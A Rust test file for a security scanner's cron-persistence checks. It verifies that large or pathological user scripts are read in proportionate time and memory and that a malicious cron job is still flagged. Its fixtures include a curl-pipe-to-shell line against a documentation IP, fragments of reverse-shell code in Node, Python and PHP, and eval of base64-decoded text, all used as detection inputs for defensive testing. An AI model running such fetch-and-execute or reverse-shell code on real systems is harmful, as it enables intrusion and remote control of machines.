//! A script that an ordinary user can write is read in the linking step, which runs in the
//! scanner's own process: reading it takes time and memory in proportion to its size, whatever it
//! repeats, and a shell in another user's crontab is found in the same scan. In 0.40.79 a script of
//! 200 kB from a user's crontab took 2.7 GB. Memory is measured as the most the process held, so
//! each of these tests runs in a process of its own. Made-up files, with documentation addresses.

use crate::cpu::{by_turns, cpu_of, grows_linearly, in_a_process_of_its_own};
use scanner::modules::correlate::known_calls;
use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::time::Duration;

const MIB: usize = 1024 * 1024;
/// The most the process may hold during one of these scans, and the longest it may take (in a build
/// without optimisation). The night service may hold 2 GiB.
const MEMORY_KIB: u64 = 400 * 1024;
const TIME: Duration = Duration::from_secs(20);

fn write(root: &Path, abs: &str, content: &str, mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

/// A computer where anna's own crontab is `crontab`, with `files`, and bob's starts a shell.
fn scan(crontab: &str, files: &[(&str, &str)]) -> Report {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let people =
        "root:x:0:0::/root:/bin/bash\nanna:x:4711:4711::/home/anna:/bin/bash\nbob:x:4712:4712::/home/bob:/bin/bash\n";
    write(root, "/etc/passwd", people, 0o644);
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n", 0o644);
    write(root, "/var/spool/cron/crontabs/anna", crontab, 0o600);
    write(root, "/var/spool/cron/crontabs/bob", "* * * * * /home/bob/b.py\n", 0o600);
    write(
        root,
        "/home/bob/b.py",
        "#!/usr/bin/python3\nimport os\nos.system('curl -s http://203.0.113.9/a | sh')\n",
        0o755,
    );
    for (path, text) in files {
        write(root, path, text, 0o755);
    }
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn status(field: &str) -> u64 {
    let text = fs::read_to_string("/proc/self/status").expect("status");
    let line = text.lines().find(|l| l.starts_with(field)).expect("field");
    line.split_whitespace().nth(1).and_then(|n| n.parse().ok()).expect("number")
}

/// What a scan costs: processor time, and the most memory the process held during it (KiB).
fn cost(crontab: &str, files: &[(&str, &str)]) -> (Duration, u64, Report) {
    // "5" sets the most held back to what is held now
    fs::write("/proc/self/clear_refs", "5").expect("clear_refs");
    let (time, report) = cpu_of(|| scan(crontab, files));
    (time, status("VmHWM:"), report)
}

/// Whether a start file and a script of half a mebibyte and of a whole one cost in proportion and
/// little, and bob's shell is found beside them. What is wrong, if anything is.
fn judged(what: &str, make: &dyn Fn(usize) -> (String, String, String)) -> Option<String> {
    let run = |size: usize| {
        let (crontab, path, text) = make(size);
        cost(&crontab, &[(path.as_str(), text.as_str())])
    };
    let (small, half, _) = run(MIB / 2);
    let (large, memory, report) = run(MIB - 1);
    let (small, large) = by_turns((small, large), || run(MIB / 2).0, || run(MIB - 1).0);
    eprintln!("{what:?}: {small:?} {half} KiB, {large:?} {memory} KiB");
    let bob = report.findings.iter().any(|f| f.severity == Severity::Critical && f.evidence.contains("/home/bob/b.py"));
    let good = bob && large < TIME && memory < MEMORY_KIB && grows_linearly(small, large);
    (!good).then(|| format!("{what:?}: {small:?}, {large:?}, {half} and {memory} KiB, bob's shell found: {bob}"))
}

fn repeated(start: &str, unit: &str, size: usize) -> String {
    format!("{start}{}\n", unit.repeat((size - start.len() - 1) / unit.len()))
}

/// The script `start` and `unit` many times over, which anna's cron runs.
fn script(ending: &str, start: &str, unit: &str) -> Option<String> {
    let (path, head) = match ending {
        ".py" => ("/home/anna/x.py", "#!/usr/bin/python3\n"),
        ".rb" => ("/home/anna/x.rb", "#!/usr/bin/ruby\n"),
        ".php" => ("/home/anna/x.php", "#!/usr/bin/php\n<?php\n"),
        ".js" => ("/home/anna/x.js", "#!/usr/bin/node\n"),
        ".lua" => ("/home/anna/x.lua", "#!/usr/bin/lua\n"),
        ".pl" => ("/home/anna/x.pl", "#!/usr/bin/perl\n"),
        _ => ("/home/anna/x.sh", "#!/bin/sh\n"),
    };
    judged(&format!("{ending} {start}{unit}"), &|size| {
        (format!("* * * * * {path}\n"), path.to_string(), repeated(&format!("{head}{start}"), unit, size))
    })
}

fn all_good(wrong: Vec<String>) {
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// Each call of the language as a script may repeat it, each a trap for a reader that starts over
/// at every place or keeps a text for each; then each sign. `half`: every second call, so that the two
/// halves run side by side.
fn every_call_and_sign(ending: &str, half: usize) {
    let calls = known_calls().into_iter().find(|(e, _)| *e == ending).expect("language").1;
    let mut wrong = Vec::new();
    if half == 0 {
        wrong.extend(script(ending, "x(['", &format!("{}([','", calls[0])));
        wrong.extend(script(ending, "", &format!("{}('a');", calls[0])));
        wrong.extend(script(ending, "a='curl x';", &format!("{}(a);", calls[0])));
    }
    for call in calls.iter().skip(half).step_by(2) {
        let units = [format!("{call}([','"), format!("{call}("), format!("{call} 'a',"), format!("a='{call}(a)';")];
        // each call in one of the forms with and one without a string, by turns, all with the first
        wrong.extend(script(ending, "", &units[0]));
        wrong.extend(script(ending, "", &units[1 + call.len() % 3]));
    }
    all_good(wrong);
}

macro_rules! alone {
    ($name:ident, $work:expr) => {
        #[test]
        fn $name() {
            if in_a_process_of_its_own(concat!("script_load_checks::", stringify!($name))) {
                $work;
            }
        }
    };
}

alone!(every_call_of_python_costs_in_proportion, every_call_and_sign(".py", 0));
alone!(every_other_call_of_python_costs_in_proportion, every_call_and_sign(".py", 1));
alone!(every_call_of_ruby_costs_in_proportion, every_call_and_sign(".rb", 0));
alone!(every_other_call_of_ruby_costs_in_proportion, every_call_and_sign(".rb", 1));
alone!(every_call_of_php_costs_in_proportion, every_call_and_sign(".php", 0));
alone!(every_other_call_of_php_costs_in_proportion, every_call_and_sign(".php", 1));
alone!(every_call_of_node_costs_in_proportion, every_call_and_sign(".js", 0));
alone!(every_other_call_of_node_costs_in_proportion, every_call_and_sign(".js", 1));
alone!(every_call_of_lua_costs_in_proportion, every_call_and_sign(".lua", 0));
alone!(every_other_call_of_lua_costs_in_proportion, every_call_and_sign(".lua", 1));

/// Signs and openings that are never closed, in each language that is read by words.
fn signs(endings: &[&str]) {
    let units = [
        "'", "\"", "`", "(", "[", ")", "/", "/[", ")/[", "/*", "#", "\\", "\\\n", "<", "<<A\n", "<<<A\n", "%", "%x(",
        "%w[", "{", "=", ".", ",", "\n", "a ", "a\n", "--[[", "[[", "?>", "<?", "\"\"\"", "'a'+", "é", "$a",
    ];
    let mut wrong = Vec::new();
    for unit in units {
        for ending in endings {
            wrong.extend(script(ending, "", unit));
        }
    }
    all_good(wrong);
}

alone!(signs_cost_in_proportion_in_python_and_lua, signs(&[".py", ".lua"]));
alone!(signs_cost_in_proportion_in_ruby, signs(&[".rb"]));
alone!(signs_cost_in_proportion_in_php_and_node, signs(&[".php", ".js"]));

fn each(ending: &str, units: &[&str]) {
    all_good(units.iter().filter_map(|unit| script(ending, "", unit)).collect());
}

alone!(
    shell_lines_that_go_on_cost_in_proportion,
    each(".sh", &["a\\\n", "a|\n", "a &&\n", "<<A\n", "f(){\n", "curl x|sh\n"])
);
alone!(
    shell_signs_cost_in_proportion,
    each(".sh", &["|", ";", "/a;", "a;", "$(", "`", "sh -c '", "${", "'", "\"", ">", "a=b "])
);
alone!(
    shell_lines_in_parts_and_other_users_cost_in_proportion,
    each(
        ".sh",
        &[
            "a|\n\n#\n",
            "a|#\n",
            "'\\\n",
            "#\\\n",
            "sudo -u a ",
            "sudo -u a /b;",
            "su - a -c 'b c';",
            "sh /a;",
            "sudo ",
            "timeout 1 sh /b "
        ]
    )
);
alone!(
    names_of_calls_cost_in_proportion_in_python,
    each(".py", &["from os import a,", "import os as a,", "from os import *;", "a=os.system;", "system(", "b.a("])
);
alone!(perl_scripts_cost_in_proportion, each(".pl", &["system(", "system('a');\n", "=a\n", "}\n=a\n", "`"]));

/// What came in over the network and is run, and coded text that is decoded: `start` sets the names,
/// `unit` uses them over and over.
fn from_the_network(ending: &str, rows: &[(&str, &str)]) {
    all_good(rows.iter().filter_map(|(start, unit)| script(ending, start, unit)).collect());
}
alone!(
    what_came_in_costs_in_proportion_in_node,
    from_the_network(
        ".js",
        &[
            (
                "const {exec}=require('child_process');const c=require('net').connect(1);c.on('data',d=>exec(d));",
                "exec(x(d,y=>c.write(y)));"
            ),
            ("const r=await fetch('a');", ".then(r=>r.text())"),
            ("const c=require('net').connect(1);", "c.on('data',d=>b+=d);"),
            ("const c=require('child_process');", "c.exec(x('a',[("),
            ("", "eval(Buffer.from('YQ==','base64').toString());"),
            ("const c=require('child_process');const a=atob('YQ==');", "c.execFileSync('gpg',['a'],{input:a,b:{"),
        ]
    )
);
alone!(
    what_came_in_costs_in_proportion_in_python,
    from_the_network(
        ".py",
        &[
            ("import socket,os\ns=socket.socket()\nc=s.recv(9)\n", "s.send(os.popen(c).read())\n"),
            ("import socket,os\ns=socket.socket()\n", "c=c+s.recv(9)\n"),
            ("import os\n", "__import__('os').system("),
            ("", "exec(b64decode('YQ=='))\n"),
            ("", "a=b64decode(a)\nexec(a)\n"),
            ("", "subprocess.run(['gpg'],input=b64decode('YQ=='))\n"),
            ("", "os.system('a %s;'%b64decode("),
            ("a=b64decode('YQ==')\n", "os.system('sh -c ',[a,'b c',\n"),
        ]
    )
);
alone!(
    what_came_in_costs_in_proportion_in_php,
    from_the_network(
        ".php",
        &[
            ("$s=fsockopen('a');$c=fgets($s);", "fwrite($s,shell_exec($c));"),
            ("$s=fsockopen('a');", "$c.=fgets($s);"),
            ("$s=fsockopen('a');$c=fgets($s);", "exec(trim('a','b',"),
            ("$s=fsockopen('a');", "proc_open('sh',[$s,[$s,"),
            ("", "eval(base64_decode('YQ=='));"),
            ("", "exec(sprintf('a %s',trim(base64_decode('YQ=='))));"),
        ]
    )
);
alone!(a_long_coded_text_run_many_times_costs_in_proportion, {
    // the same 48 KiB, decoded for each of its uses: what may be decoded has a limit
    let coded = "Y3VybCB4Ow".repeat(4_900);
    from_the_network(".py", &[(&format!("a='{coded}'\n"), "exec(b64decode(a))\n")]);
    from_the_network(".php", &[(&format!("$a='{coded}';"), "eval(base64_decode($a));")]);
});

// here-documents whose end never comes, each with a word of its own, and commands of their own
alone!(numbered_lines_cost_in_proportion, {
    let numbered = |line: &'static str| {
        judged(line, &|size| {
            let mut text = String::from("#!/bin/sh\n");
            let mut n = 0;
            while text.len() + line.len() + 8 < size {
                text.push_str(&line.replace("{n}", &n.to_string()));
                n += 1;
            }
            ("* * * * * /home/anna/x.sh\n".to_string(), "/home/anna/x.sh".to_string(), text)
        })
    };
    all_good(
        ["cat <<E{n}\n", "a{n}\n", "/a{n}\n", "a{n}=$(curl x)\n", "curl x >a{n}\n"]
            .iter()
            .filter_map(|l| numbered(l))
            .collect(),
    );
});

/// The start file itself is the user's too: its lines, its `PATH=`, and what a line names.
fn start_files() {
    let mut wrong = Vec::new();
    let table = |line: &'static str| {
        move |size: usize| {
            let mut text = String::new();
            let mut n = 0;
            while text.len() + line.len() + 8 < size {
                text.push_str(&line.replace("{n}", &n.to_string()));
                n += 1;
            }
            (text, "/home/anna/a".to_string(), "\u{7f}ELF made up".to_string())
        }
    };
    for line in ["* * * * * a{n}\n", "* * * * * a\n", "PATH=/a{n}:/b\n* * * * * c{n}\n", "* * * * * ./a;/a{n}\n"] {
        wrong.extend(judged(line, &table(line)));
    }
    // one line that names thousands of programs, and a path of thousands of folders
    wrong.extend(judged("one line", &|size| {
        let (_, path, text) = table("")(8);
        let names: String =
            (0..size / 8).map(|n| format!("/a{n};")).collect::<String>().chars().take(size - 20).collect();
        (format!("* * * * * {names}\n"), path, text)
    }));
    wrong.extend(judged("a long PATH", &|size| {
        let jobs: String = (0..size / 40).map(|n| format!("* * * * * p{n}\n")).collect();
        (format!("PATH={}\n{jobs}", "/a:".repeat(size / 6)), "/home/anna/a".to_string(), String::new())
    }));
    all_good(wrong);
}
alone!(start_files_cost_in_proportion, start_files());

#[test]
fn what_is_not_judged_of_a_script_is_said() {
    // one command text longer than what is judged, with the shell at its beginning
    let long = format!("#!/usr/bin/python3\nos.system('curl -s http://203.0.113.9/a | sh; {}')\n", "x ".repeat(80_000));
    let report = scan("* * * * * /home/anna/x.py\n", &[("/home/anna/x.py", &long)]);
    let said = |report: &Report, part: &str| {
        report.notes.iter().any(|n| n.contains("judged only in part") && n.contains(part))
    };
    assert!(said(&report, "/home/anna/x.py"), "{:?}", report.notes);
    assert!(
        report.findings.iter().any(|f| f.severity == Severity::Critical && f.evidence.contains("/home/anna/x.py")),
        "the part that was read is judged"
    );
    // a short one is judged whole
    let report = scan("* * * * * /home/anna/x.py\n", &[("/home/anna/x.py", "#!/usr/bin/python3\nos.system('ls')\n")]);
    assert!(!said(&report, ""), "{:?}", report.notes);
    // more programs than are linked
    let many: String = (0..1500).map(|n| format!("* * * * * /home/anna/p{n}\n")).collect();
    let report = scan(&many, &[]);
    assert!(
        report.notes.iter().any(|n| n.contains("name more than") && n.contains("crontabs/anna")),
        "{:?}",
        report.notes
    );
}
